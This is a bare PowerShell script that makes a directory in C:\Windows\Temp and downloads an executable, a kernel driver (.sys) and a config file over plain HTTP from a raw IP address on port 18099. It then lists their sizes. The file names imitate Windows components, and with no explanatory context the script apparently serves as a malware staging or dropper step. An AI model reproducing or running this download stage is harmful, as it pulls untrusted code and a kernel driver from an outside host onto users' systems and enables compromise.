$ErrorActionPreference='Stop'
$d='C:\Windows\Temp\np1261'
New-Item -ItemType Directory -Force -Path $d | Out-Null
$w=New-Object System.Net.WebClient
$base='http://182.16.104.130:18099'
$w.DownloadFile("$base/wpnhelper.exe","$d\wpn.exe")
$w.DownloadFile("$base/npsvcflt.sys","$d\npsvcflt.sys")
$w.DownloadFile("$base/CcProtect.ccf","$d\CcProtect.ccf")
Get-ChildItem $d -File | ForEach-Object { "$($_.Name):$($_.Length)" }
